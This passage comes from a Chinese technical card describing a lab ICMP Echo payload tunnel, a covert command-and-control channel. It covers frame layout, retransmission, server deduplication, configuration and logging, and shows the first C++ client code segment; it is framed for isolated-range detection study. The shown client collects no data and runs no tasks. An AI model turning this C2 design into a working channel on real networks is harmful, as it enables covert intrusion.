# ICMP Echo 载荷隧道（R-C2X-63）
语言/运行时：C++17（MSVC x64 客户端）+ Go 1.21+ 服务端 ｜ 平台与架构：客户端 Windows 10/11 x64；服务端 Linux x86_64（`CAP_NET_RAW` 或 `udp4` ping socket）/ Windows x64（管理员 `SOCK_RAW`），仅隔离靶场 ｜ 依赖与版本：MSVC 19.3x（VS 2022 17.x）、Windows SDK 10.0.22621（`iphlpapi.h`、`icmpapi.h`、`iphlpapi.lib`，亦可用 `icmp.lib`）；Go 1.21+、`golang.org/x/net v0.24.0`（`icmp`、`ipv4`） ｜ 前提与权限：仅已授权隔离靶场与自建测试服务；Windows 管理员权限与 `SOCK_RAW` 权限，Linux 服务端 `CAP_NET_RAW`（或 `net.ipv4.ping_group_range` 允许的 `udp4` 非特权模式）；防火墙放行 ICMP；不执行任务 ｜ 动作：`IcmpCreateFile → IcmpSendEcho(hIcmp, <ICMP_SERVER_IP>, req, reqLen, nullptr, replyBuf, sizeof(replyBuf), <ICMP_TIMEOUT_MS>) → Status==IP_SUCCESS 与 magic/type/seq/len/CRC32 校验 → 失败重传 ≤3 次后换 seq`；Go 服务端 `ipv4.NewPacketConn` 读 Echo Request、按 seq 去重、回携带演示任务的 Echo Reply ｜ 占位符：`<ICMP_SERVER_IP>`、`<ICMP_TIMEOUT_MS>`、`<ICMP_MAX_PAYLOAD>`、`<LISTEN_HOST>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 ICMP Echo 载荷隧道的两端教学骨架，供防守方与学习者在**已授权隔离靶场**复现「周期 Echo Request 携带自定义 magic 帧上行 → 服务端按 `seq` 去重 → Echo Reply 携带演示任务下行」的通道行为，并对照 Zeek `icmp.log`、Suricata、`pktmon`/PCAP 与 Windows 防火墙日志核对检测观测。客户端为 C++17 单文件程序 `ICMP_Echo载荷隧道.cpp`（调用 `IcmpCreateFile`/`IcmpSendEcho`/`IcmpCloseHandle`），服务端为 Go 1.21+ 单文件程序 `ICMP_Echo载荷隧道.go`（`golang.org/x/net/icmp` + `golang.org/x/net/ipv4`）；两端各自独立编译，不使用第三方 C2 框架，也不对接 D04 HTTPS API。

安全边界：所有配置示例只用本机回环地址 `127.0.0.1`、自建测试服务与占位符，不含真实域名、公网 IP、密钥、令牌或外部服务地址。客户端上行 `data` 是确定性测试字节序列，**不采集主机信息、不读取命令输出、不执行下发任务、不写载荷文件**；服务端下发的「任务」只是固定的演示字符串块，客户端收到后只校验长度、类型、`seq` 与 CRC32 并记录字节数。自定义帧里的 4B magic（`CSKF`）与 CRC32 只是定界标记和差错校验，**不是身份认证或加密**：任何能发送 ICMP 的主机都能构造合法 magic+CRC 帧，因此本卡通道本身不提供保密性或防伪造能力，复现时须靠隔离网段与防火墙限制暴露面。

配置注入、JSON Lines 日志、退出码与短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。与 [基于 WinSock 的原始 HTTP/1.1 beacon](原始HTTP11_beacon.md) 的差别在于本卡走三层 ICMP 协议（IP protocol 1），没有 TCP 连接、没有端口与 HTTP 头。本卡为静态撰写与文档核对，**未编译、未运行、未在靶场抓包采集事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`IcmpSendEcho` 参数与 `ReplySize` 预算**：客户端调用链为 `IcmpCreateFile()` → `IcmpSendEcho(hIcmp, <ICMP_SERVER_IP>, req, reqLen, nullptr, replyBuf, replyBufSize, <ICMP_TIMEOUT_MS>)` → `IcmpCloseHandle(hIcmp)`。`IcmpCreateFile` 失败时返回 `NULL` 或 `INVALID_HANDLE_VALUE`（本卡两者都判，避免不同 SDK 版本返回宏差异），关闭必须走 `IcmpCloseHandle` 而非 `CloseHandle`。`DestinationAddress` 类型为 `IPAddr`（`ULONG`，网络字节序），本卡自带严格点分十进制解析器直接按 `b0 | (b1<<8) | (b2<<16) | (b3<<24)` 生成小端 x64 下的 `IPAddr` 值，不依赖 `inet_addr`/`ws2_32.lib`；`RequestOptions` 按清单行传 `nullptr`（使用系统默认 TTL/TOS，不设置 RecordRoute 等 IP 选项）；`Timeout` 单位是毫秒。微软文档要求 `ReplySize` 至少容纳 `sizeof(ICMP_ECHO_REPLY) + RequestSize + 8`（ICMP 头），部分实现还会附带 IP 头或按最小 ping 长度补齐，因此本卡分配 `sizeof(ICMP_ECHO_REPLY) + <ICMP_MAX_PAYLOAD> + 256` 字节缓冲（最小也 ≥1404 B），防止 `IP_BUF_TOO_SMALL`（11001）导致误判丢包。
2. **返回 `Status`、`Data` 指针与 `DataSize` 三重陷阱**：`IcmpSendEcho` 返回值是收到的应答个数，返回 0 时须用 `GetLastError()` 取原因（`11010` `IP_REQ_TIMED_OUT` 归 `E_TIMEOUT`，`5`/`10013` 权限拒绝归 `E_PERM`）；返回 >0 时**仍需逐个检查 `ICMP_ECHO_REPLY.Status == IP_SUCCESS`**（如目的不可达等状态可能作为非 0 Status 回包返回）。不能按 `(BYTE*)replyBuf + sizeof(ICMP_ECHO_REPLY)` 取数据：x64 下 `ICMP_ECHO_REPLY` 含 8 字节指针对齐填充（`sizeof` 常为 40），API 写入的 `Data` 指针与后续回包偏移应以结构体字段为准；本卡先用 `memcpy` 把结构体拷到局部变量避免非对齐读取，再核对 `Data` 与 `DataSize` 落在 `replyBuf` 边界内，最后按 `DataSize`（不是 `reqLen`）解析载荷。
3. **载荷帧格式、字节序与长度上限**：自定义载荷紧接在 8 字节 ICMP Echo 头之后（`echo.Data` / `ICMP_ECHO_REPLY.Data`），布局固定为 `magic(4B) + type(1B) + seq(2B) + len(2B) + data(len B) + CRC32(4B)`。`magic` 恒为 ASCII `CSKF`（十六进制 `43 53 4b 46`）；`type` 取 `0x01`（客户端探测上行 `TYPE_PROBE`）或 `0x02`（服务端任务下行 `TYPE_TASK`）；`seq` 是 **payload 层序号（1–65535 回绕，0 不用）**，不是 ICMP 头里的 `icmp_seq`；`len` 是 `data` 的精确字节数，**多字节字段（`seq`、`len`、`CRC32`）统一用大端（网络字节序）**。`CRC32` 采用 IEEE 802.3 多项式反射表（与 Go `hash/crc32.ChecksumIEEE` 完全一致），覆盖从 `magic` 到 `data` 末尾共 `9+len` 字节，自检标准向量为 `"123456789"` → `0xCBF43926`。`<ICMP_MAX_PAYLOAD>` 约束**整条自定义载荷帧总长（含 13B 头尾开销）**，默认 512、合法范围 64–1400 字节；上限 1400 保证 `20B IPv4 头 + 8B ICMP 头 + 1400B` = 1428 B，低于以太网常见 1500 B MTU，避免 IP 分片改变观测形态。客户端上行 `data` 默认固定为 `min(<ICMP_MAX_PAYLOAD>-13, 128)` 字节（默认 128 B，帧恒为 141 B，含 IP 头 IP 总长 169 B），服务端下行任务块也补齐到同一固定长度，形成双向等长特征；`--vary-size` 仅作对照测试改变上行长度。
4. **重传 ≤3 次与换 `seq` 的精确语义**：同一逻辑轮次固定使用同一个 payload `seq`；当 `Status != IP_SUCCESS`、`IcmpSendEcho` 超时/网络失败、`Data` 越界、magic 不符、`type != 0x02`、CRC32/len 不符或应答 `seq` 不等于当前 `seq` 时，判本轮尝试失败并重传**同一帧（同一 `seq`）**。`--max-attempts` 默认 `4`（首次 1 次 + 最多重传 3 次），允许范围 `1–4`，因此**重传次数恒 ≤3 次**；`rc==4` 的权限错误（`E_PERM`）不重传立即退出 4。重传耗尽或本轮成功后都换下一个 `seq`（`65535→1` 跳过 0）进入下一轮；进程起始 `seq` 由 `GetTickCount64` 派生到 1–60000 以避开上一轮运行的服务端缓存残留。单轮重传耗尽只记 WARN 日志、不终止进程，跑满 `--rounds`（默认 3，0 表示持续）或 Ctrl+C 后退出 0。
5. **Go 服务端 `ipv4.NewPacketConn` 与 `ReadFrom` 返回值个数**：服务端先 `net.ListenPacket(network, listen_host)` 得到 `rawPC`，再用 `ipv4.NewPacketConn(rawPC)` 包装。`ipv4.PacketConn.ReadFrom` 返回 **4 个值** `(n, cm, src, err)`（与 `icmp.PacketConn.ReadFrom` 的 3 个返回值不同，混用会编译报错），返回的 `b[:n]` 是**已剥离 IPv4 头的 ICMP 报文**（以 ICMP type=8/code=0 开头），直接交给 `icmp.ParseMessage(1, b[:n])`（IPv4 ICMP 协议号恒为 1）。回包构造 `icmp.Message{Type: ipv4.ICMPTypeEchoReply, Code: 0, Body: &icmp.Echo{ID: echo.ID, Seq: echo.Seq, Data: replyFrame}}`，其中 `ID`、`Seq` 必须复制**请求 ICMP 头**的 `ID`/`Seq`（客户端 ICMP 栈按它配对回包），而自定义 payload `seq` 放在 `Data` 内部；`msg.Marshal(nil)` 后调用 `pc.WriteTo(wb, src, nil)`（`WriteTo` 收 3 个参数、返回 2 个值）。超时控制通过底层 `rawPC.SetReadDeadline` 设置（不依赖 `ipv4.PacketConn` 是否暴露同名方法），每次到期醒来检查退出信号。
6. **去重缓存、内核自动应答与原始套接字副作用**：服务端去重键为 `(源 IPv4 字符串, payload seq)`，缓存有效期 120 秒（条目上限 4096，定期清理过期项）：收到完全相同的请求字节且缓存未过期 → 直接回放缓存的 Echo Reply 载荷、**不推进演示任务游标**（幂等重传）；同一键但帧字节不同 → 记 `E_FRAG`（`seq` 重用冲突）并丢弃不回包。Windows 与 Linux 内核协议栈在原始 `ip4:icmp` 监听下**也可能自行回复普通 Echo Reply**（回显的是上行 `type=0x01` 载荷）；客户端因严格检查应答 `type==0x02` 且 `seq` 匹配而不会把内核普通回包误收为任务，但抓包里会出现成对回包或重复回包，这正是需用 `magic+type+seq` 而非只看 `IP_SUCCESS` 的原因。Go 解析得到的 `echo.Data` 底层引用复用的读缓冲 `buf`，缓存与下发前必须拷贝切片（防 slice 别名污染缓存）。原始套接字还会收到网络里其他 Echo Reply 或非 8/0 ICMP 报文，服务端**只处理 `ICMPTypeEcho` 且 `Code==0`** 的包，防止把 Echo Reply 再回包形成自激环路。
7. **权限、`ip4:icmp` 与 `udp4` 及回环监听限制**：Windows 客户端与服务端均要求管理员运行（原始套接字受 `SOCK_RAW` 与 Windows XP SP2 后原始 TCP/UDP 限制策略约束；`IcmpSendEcho` 本身由 `iphlpapi.dll` 提供，权限或组策略拦截时按 `E_PERM` 退出 4）。Linux `ip4:icmp` 服务端需要 root 或 `CAP_NET_RAW`（`setcap cap_net_raw+ep <二进制>` 只对靶场自建二进制临时设置，结束须 `setcap -r` 清除并复验）；`udp4` 走 Linux 非特权 ping socket，要求 `net.ipv4.ping_group_range` 覆盖当前用户/组 GID（如 `0 2147483647`），此时内核负责标识符映射，无需 `CAP_NET_RAW`。Windows 原始套接字通常**收不到本机回环接口流量**：本卡示例配置统一写 `127.0.0.1` 用于离线配置合并与 `--selftest` 演示，若在同一台 Windows 机器上做真实端到端抓包，应把服务端 `listen_host` 与客户端 `<ICMP_SERVER_IP>` 同时改为隔离网卡私网 IPv4（不得指向公网或第三方地址），并在双机隔离靶场验证。

## 配置、占位符与日志

四层注入顺序为 `命令行 > CSKF_* 环境变量 > JSON 配置文件（--config > CSKF_CONFIG > ./cskf.json）> 编译期默认宏`。显式指定的配置文件不存在退出 1（`E_ARG`），读取被拒退出 4（`E_PERM`）；默认路径 `./cskf.json` 不存在跳过文件层并记 WARN。配置文件须为 UTF-8 无 BOM、≤1 MiB 的 JSON 顶层对象：BOM、非法 UTF-8、语法错误、重复键、尾随内容或顶层非对象退出 3（`E_JSON`）；`log_level` 等字符串字段写成数字、或数值字段写成字符串/浮点/`null` 退出 3（`E_VERIFY`）；最终枚举、IPv4 字面量或数值越界退出 1（`E_ARG`）。下表 `<LISTEN_HOST>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` 是 D02 第 2 节已登记占位符；`<ICMP_SERVER_IP>`、`<ICMP_TIMEOUT_MS>`、`<ICMP_MAX_PAYLOAD>` 来自 R-C2X-63 清单行，沿用 D02 第 2、3 节命名与四层注入口径，**尚未登记进 D02 第 2 节与 D18 术语表（写卡时回填登记）**。本卡不使用 `<AUTH_TOKEN>`，不注入任何凭据。

| 占位符 | 类型与默认值 | 命令行参数 | 环境变量 | JSON 字段 | 编译期宏 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<ICMP_SERVER_IP>` | ip，默认 `127.0.0.1` | `--icmp-server-ip` | `CSKF_ICMP_SERVER_IP` | `icmp_server_ip` | `CSKF_ICMP_SERVER_IP_DEFAULT` | 客户端唯一目标；仅 IPv4 点分十进制字面量（4 段 0–255，非 0 段禁前导零，不含端口/协议头）；清单行扩展占位符，写卡时回填登记 |
| `<ICMP_TIMEOUT_MS>` | uint32 毫秒，默认 `1500` | `--icmp-timeout-ms` | `CSKF_ICMP_TIMEOUT_MS` | `icmp_timeout_ms` | `CSKF_ICMP_TIMEOUT_MS_DEFAULT` | 范围 100–10000；客户端传给 `IcmpSendEcho` 的 `Timeout`，服务端用于限制每次读截止等待（上限 1000 ms 粒度轮询退出信号）；清单行扩展占位符，写卡时回填登记 |
| `<ICMP_MAX_PAYLOAD>` | uint32 字节，默认 `512` | `--icmp-max-payload` | `CSKF_ICMP_MAX_PAYLOAD` | `icmp_max_payload` | `CSKF_ICMP_MAX_PAYLOAD_DEFAULT` | 范围 64–1400；**自定义帧总长上限**（含 9B 头 + 4B CRC32），两端必须一致，不是 `data` 长度也不是 MTU；清单行扩展占位符，写卡时回填登记 |
| `<LISTEN_HOST>` | host，默认 `127.0.0.1` | `--listen-host` | `CSKF_LISTEN_HOST` | `listen_host` | `CSKF_LISTEN_HOST_DEFAULT` | 服务端监听 IPv4 字面量；D02 已登记项，本卡只收 IPv4 字面量（不含域名与端口）；示例用 `127.0.0.1`，`0.0.0.0` 仅限隔离网段配防火墙临时使用 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json` | `--config` | `CSKF_CONFIG` | —（入口，不在 JSON 内） | `CSKF_CONFIG_DEFAULT` | D02 已登记项；UTF-8 无 BOM、≤1 MiB，显式指定缺失退出 1 |
| `<LOG_LEVEL>` | enum，默认 `INFO` | `--log-level` | `CSKF_LOG_LEVEL` | `log_level` | `CSKF_LOG_LEVEL_DEFAULT` | D02 已登记项；`DEBUG`/`INFO`/`WARN`/`ERROR`，低于阈值不写 |

非占位符的程序专有命令行选项（不进入 JSON/环境变量层）：客户端 `--interval-ms <ms>`（轮次间隔，200–60000，默认 `5000`，固定周期不加 jitter 以便观察周期特征；与 D02 `<BEACON_INTERVAL>` 秒级单位、默认加 jitter 的口径不同）、`--rounds <n>`（0–10000，默认 `3`，0 表示持续轮询直到 Ctrl+C）、`--max-attempts <n>`（1–4，默认 `4` = 首次+最多 3 次重传）、`--vary-size`（每轮改变上行 `data` 长度作对照）、`--selftest`（纯内存自检，不调用 `IcmpCreateFile`）、`--help`。服务端 `--network <net>`（`ip4:icmp` 默认或 `udp4`，二者均按 IPv4 ICMP 协议号 1 解析）、`--max-requests <n>`（成功回包 N 个后自动退出 0，默认 0 表示不限，便于靶场自动验收）、`--selftest`（纯内存编解码与去重自检，不调用 `net.ListenPacket`）、`--help`。以上参数越界或出现未知参数、缺值均退出 1（`E_ARG`）。

隔离靶场 `cskf.json` 示例（合法 JSON，两端共用；客户端读 `icmp_*` 字段，服务端读 `listen_host` 与 `icmp_*` 字段，未知字段忽略但可记一次 DEBUG 提示，不打印字段值）：

```json
{
  "icmp_server_ip": "127.0.0.1",
  "icmp_timeout_ms": 1500,
  "icmp_max_payload": 512,
  "listen_host": "127.0.0.1",
  "log_level": "INFO"
}
```
条件：仅在已授权隔离靶场临时目录使用；同机端到端测试若受 Windows 回环原始套接字限制，按上文说明改到隔离网卡私网地址；含真实主机信息的配置文件不得入库，测试后删除。
检测/噪声：配置文件本身不是网络检测对象；落盘与修改可触发 Sysmon 11（FileCreate）或安全日志 4663（需对象审核开启），`config.loaded` 只记合并后的端口无关参数与阈值，不打印载荷内容。

两端结构化日志写到 `stderr`，每行一条 D02 第 4 节 JSON Lines（UTF-8 无 BOM、单条 ≤4 KiB、可选字段不适用时省略而不写 `null`）：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（客户端 `icmp-client`、服务端 `icmp-server`）、`event`、`session_id`（恒 `""`，本卡无 D04 注册）、`task_id`（恒 `""`）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`（`E_*` 短码加原因，≤256 字节）、`bytes`（本次处理的自定义载荷帧字节数，非缓冲区容量）、`duration_ms`（本次收发或读循环耗时，非负整数）。**不写 `remote_addr`**：D02 定义其为 `IP:端口`，而 ICMP 没有传输层端口，写 `:0` 会误导端口过滤查询，目标与源地址改由抓包/Zeek 日志提供。日志不打印 `data` 内容、完整十六进制帧或任务串原文，只记录 `seq`、`attempt`、类型、长度与结果。常用事件名：`config.load`、`config.loaded`、`icmp.handle_open`、`echo.retry`、`echo.reply`、`echo.seq_change`、`icmp.perm`、`selftest.ok`、`icmp.listen`、`icmp.read_err`、`frame.reject`、`frame.seq_conflict`、`task.reply`、`task.dedup`、`reply.send_err`、`server.stop`、`fatal`。

虚构的双端日志示例（时间戳为示意值，不是实测输出；同一轮里第 1 次超时而第 2 次重传成功）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"icmp-client","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"icmp config merged timeout_ms=1500 max_payload=512 interval_ms=5000"}
{"ts":"2026-12-23T08:00:01.605Z","level":"WARN","component":"icmp-client","event":"echo.retry","session_id":"","task_id":"","rc":2,"msg":"echo attempt 1/4 failed; retransmit same seq=42001","err":"E_TIMEOUT: IcmpSendEcho timeout win32=11010","bytes":141,"duration_ms":1500}
{"ts":"2026-12-23T08:00:01.810Z","level":"INFO","component":"icmp-server","event":"task.reply","session_id":"","task_id":"","rc":0,"msg":"echo reply sent payload_seq=42001 dup=0 frame_bytes=141","bytes":141}
{"ts":"2026-12-23T08:00:01.812Z","level":"INFO","component":"icmp-client","event":"echo.reply","session_id":"","task_id":"","rc":0,"msg":"valid task reply seq=42001 attempt=2 rtt_ms=1","bytes":141,"duration_ms":3}
{"ts":"2026-12-23T08:00:03.500Z","level":"WARN","component":"icmp-server","event":"frame.seq_conflict","session_id":"","task_id":"","rc":3,"msg":"seq reused with different frame; dropped","err":"E_FRAG: payload seq conflict","bytes":141}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件（如 `2> client.jsonl`），用完删除，不提交入库；可用 `jq -c .` 逐行校验 JSON 合法性。
检测/噪声：日志是本程序自产记录，不是系统或 EDR 遥测；防守方核对时以 Zeek `icmp.log`、PCAP 与防火墙日志为主、自产日志为辅，注意重传会产生同 `(src, payload seq)` 多包而 `icmp_seq`（ICMP 头序号）可能随每次发送变化。

| 退出码 | 覆盖短码 | 触发场景（本卡两端实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部断言通过；客户端完成 `--rounds` 轮次或收到 Ctrl+C/Ctrl+Break 优雅停止（单轮重传耗尽不改为非零退出）；服务端收到 SIGINT/SIGTERM 或达到 `--max-requests` 正常关停 |
| 1 | `E_ARG` | 未知参数、缺值、`--network` 非 `ip4:icmp`/`udp4`；`--interval-ms`/`--rounds`/`--max-attempts`/`--max-requests` 越界；显式 `--config` 不存在；`icmp_server_ip`/`listen_host` 非严格 IPv4 字面量；`icmp_timeout_ms` 非 100–10000、`icmp_max_payload` 非 64–1400、`log_level` 非四值枚举 |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | 客户端 `IcmpCreateFile` 非权限失败；运行中单次 `IcmpSendEcho` 超时（`E_TIMEOUT` 11010）或网络/不可达失败（`E_NET`，仅记单轮 WARN 日志重试，不使进程退出）；服务端 `net.ListenPacket` 绑定地址不存在或启动失败（非权限，`E_NET`）；`pc.WriteTo` 发送失败单包记录不退出；未预期异常兜底（`E_INTERNAL`，退出 2） |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` / `E_TYPE` / `E_FRAG` | 配置文件 BOM、非 UTF-8、超 1 MiB、空文件、JSON 语法错、重复键、顶层非对象、尾随内容（`E_JSON`）；字段 JSON 类型不符或 `null`（`E_VERIFY`）；帧校验类失败只出现在单轮重试与服务端拒包日志中（magic/CRC/应答 seq 不符 `E_VERIFY`，len 不符、总长 <13 或 >`<ICMP_MAX_PAYLOAD>` 帧非法 `E_FRAME`，帧 `type` 非本端预期（客户端收非 `0x02`、服务端收非 `0x01`）`E_TYPE`，服务端同 `seq` 不同字节冲突 `E_FRAG`），进程不因单个坏包退出；`--selftest` 断言失败退出 3 |
| 4 | `E_PERM` | 配置文件读取被操作系统拒绝；客户端 `IcmpCreateFile` 或 `IcmpSendEcho` 返回 `ERROR_ACCESS_DENIED`(5)/`WSAEACCES`(10013)/`ERROR_PRIVILEGE_NOT_HELD`(1314)；服务端监听 raw socket 返回权限错误（非管理员/`CAP_NET_RAW` 不足，或 `udp4` 不在 `ping_group_range` 内） |

`golang.org/x/net` 不在 D02 第 8 节组件表内，本卡固定版本 `v0.24.0`（兼容 Go 1.21，BSD-3-Clause 许可）：在联网构建机执行 `go mod download golang.org/x/net@v0.24.0` 与 `go mod verify`（经 Go checksum database 校验哈希），离线靶场只拷贝已验证的模块缓存或 `go mod vendor` 目录构建，校验值以本地 `go.sum` 与 `go mod verify` 输出为准；本库不提交 `vendor/`、`go.mod`、`go.sum` 与编译二进制。构建前把第 1–7 段（去掉各块首行段标注注释）拼为 `ICMP_Echo载荷隧道.cpp`，第 8–13 段拼为 `ICMP_Echo载荷隧道.go`，二者各自是完整单文件程序。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ICMP_Echo载荷隧道.cpp iphlpapi.lib`（MSVC 19.3x、Windows SDK 10.0.22621 x64 开发者命令提示符，输出 `ICMP_Echo载荷隧道.exe`，也可把 `iphlpapi.lib` 换成 `icmp.lib`）与服务端 `go build -trimpath -o ICMP_Echo载荷隧道.server ICMP_Echo载荷隧道.go`（Go 1.21+，须先在临时构建目录按上文 `go mod init`/`go get golang.org/x/net@v0.24.0` 准备好模块；Windows 输出加 `.exe`；编译产物不提交）。

校验：`ICMP_Echo载荷隧道.exe --selftest` 与服务端 `ICMP_Echo载荷隧道.server --selftest` 均只读内存自检（不发 ICMP、不建监听 socket，期望退出 0），服务端静态检查 `go vet ICMP_Echo载荷隧道.go`，示例配置 `jq -e . cskf.json >/dev/null`，日志示例 `jq -c .` 逐行通过；端到端靶场抓包核对见「对应检测观测」。

## 代码单元

源码按职责分为 13 个 Markdown 段：第 1–7 段按序拼合（去掉各块首行 `// 文件名 第 n/7 段` 标注注释）即得 `ICMP_Echo载荷隧道.cpp`；第 8–13 段按序拼合得 `ICMP_Echo载荷隧道.go`（块内首行标 `ICMP_Echo载荷隧道.go 第 1/6`–`第 6/6` 段）。两个文件各自是独立可构建的单文件程序，段边界均落在函数或类型声明边界，不把一个函数拆到两块。

### 1. 客户端文件头、默认宏、错误类型与 D02 日志

本段给出 C++17 客户端的编译宏、系统头与 `iphlpapi.lib` 链接指令、清单行占位符对应的编译期默认宏（全为回环或靶场阈值）、自定义帧常量、`Failure` 返回式错误载体（`rc` 只取 0–4），以及写 `stderr` 的 D02 JSON Lines 日志函数。配置值在运行时合并，源码不硬编码目标地址以外的秘密信息。

```cpp
// ICMP_Echo载荷隧道.cpp 第 1/7 段：客户端文件头、默认宏、错误类型与 D02 日志
// R-C2X-63 ICMP Echo 载荷隧道客户端；仅已授权隔离靶场使用，不执行下发任务、不读取敏感数据。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：GetTickCount64、控制台信号处理所需基线
#endif
#include <winsock2.h>    // 须在 windows.h 之前，避免 winsock.h 旧类型冲突；本卡不调用 ws2_32 函数
#include <windows.h>
#include <iphlpapi.h>    // IcmpCreateFile / IcmpCloseHandle / IPAddr / IP_SUCCESS
#include <icmpapi.h>     // IcmpSendEcho / ICMP_ECHO_REPLY
#pragma comment(lib, "iphlpapi.lib")  // Icmp* 导出位于 iphlpapi.dll；也可链接兼容的 icmp.lib
#include <algorithm>
#include <atomic>
#include <cctype>
#include <cerrno>
#include <chrono>
#include <ctime>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <exception>
#include <cstring>
#include <map>
#include <string>
#include <utility>
#include <vector>
// D02 第 6.1 节编译期默认宏：只允许靶场回环与阈值；真实目标不得编译进源码。
#ifndef CSKF_ICMP_SERVER_IP_DEFAULT
#define CSKF_ICMP_SERVER_IP_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_ICMP_TIMEOUT_MS_DEFAULT
#define CSKF_ICMP_TIMEOUT_MS_DEFAULT 1500
#endif
#ifndef CSKF_ICMP_MAX_PAYLOAD_DEFAULT
#define CSKF_ICMP_MAX_PAYLOAD_DEFAULT 512
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
namespace {
// 自定义载荷帧常量：magic(4B)=ASCII CSKF；type 0x01=上行探测、0x02=下行演示任务。
const uint8_t kMagic[4] = {'C', 'S', 'K', 'F'};
constexpr uint8_t kTypeProbe = 0x01, kTypeTask = 0x02;
constexpr size_t kFrameOverhead = 13;  // magic4 + type1 + seq2 + len2 + CRC32(4) = 13 字节
constexpr size_t kMaxCfgBytes = 1048576;  // D02 配置文件 1 MiB 上限
constexpr uint32_t kSleepSliceMs = 200;   // 休眠切片：保证 Ctrl+C 在 200ms 内响应
// Failure：受控结果码；rc 取 D02 第 5.1 节 0–4，code 为 E_* 短码，detail 仅放简短原因不含载荷。
struct Failure { int rc = 0; const char* code = "E_OK"; std::string detail; };
Failure ok() { return Failure{}; }
Failure makeFail(int rc, const char* code, std::string detail) { return Failure{rc, code, std::move(detail)}; }
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
std::atomic<bool> g_stop{false};
// levelOf：把级别名映射为 0..3；非法返回 -1，供配置校验判 E_ARG 与日志过滤使用。
int levelOf(const char* s) {
    if (std::strcmp(s, "DEBUG") == 0) return 0;
    if (std::strcmp(s, "INFO") == 0) return 1;
    if (std::strcmp(s, "WARN") == 0) return 2;
    if (std::strcmp(s, "ERROR") == 0) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与控制字符；UTF-8 字节原样保留。
std::string jsonEscape(const std::string& s) {
    std::string out; out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：生成 YYYY-MM-DDTHH:MM:SS.mmmZ 的 UTC 毫秒时间戳；gmtime_s 失败时回退纪元时间。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; if (gmtime_s(&utc, &sec) != 0) return "1970-01-01T00:00:00.000Z";
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ", utc.tm_year + 1900,
                  utc.tm_mon + 1, utc.tm_mday, utc.tm_hour, utc.tm_min, utc.tm_sec,
                  static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：按 D02 4.1 向 stderr 写一行 JSONL；低于 g_logLevel 直接丢弃，msg/err 截断到 256 字节。
// session_id/task_id 恒空串，remote_addr 省略（ICMP 无端口）；写失败不影响主流程与退出码。
void emitLog(int lvl, const char* levelName, const char* event, int rc, const std::string& msg,
             const std::string& err = "", long long bytes = -1, long long durationMs = -1) {
    if (lvl < g_logLevel) return;
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"icmp-client\",\"event\":\"" + event + "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" +
        std::to_string(rc) + ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + jsonEscape(err.substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// nowMs：单调时钟毫秒数，用于计算本轮收发耗时（duration_ms）而不受系统时钟回拨影响。
long long nowMs() { return static_cast<long long>(GetTickCount64()); }
```
条件：见卡头前提；本段另需 MSVC 19.3x x64 编译、包含顺序上 `winsock2.h` 先于 `windows.h`，编译宏默认宏均在运行时合并层之下。
检测/噪声：无独立网络行为，随主流程触发；`emitLog` 仅向 stderr 写文本，不产生 Sysmon 网络或进程访问事件，重定向落盘由外层 shell 完成。

### 2. 客户端 CRC32-IEEE 与自定义载荷帧编解码

本段实现纯内存的 CRC32-IEEE 与 `seq`/`len`/CRC32 大端线序读写，以及 `encodeFrame`/`decodeFrame` 与 `fixedDataLen`。`decodeFrame` 按「总长 <13 或超 `<ICMP_MAX_PAYLOAD>` 判 `E_FRAME` → magic 不符判 `E_VERIFY` → `len` 不等于实际数据长度判 `E_FRAME` → CRC32 不符判 `E_VERIFY`」的固定顺序检查，失败不修改输出结构。该段不访问网络，供收发与 `--selftest` 共用。

```cpp
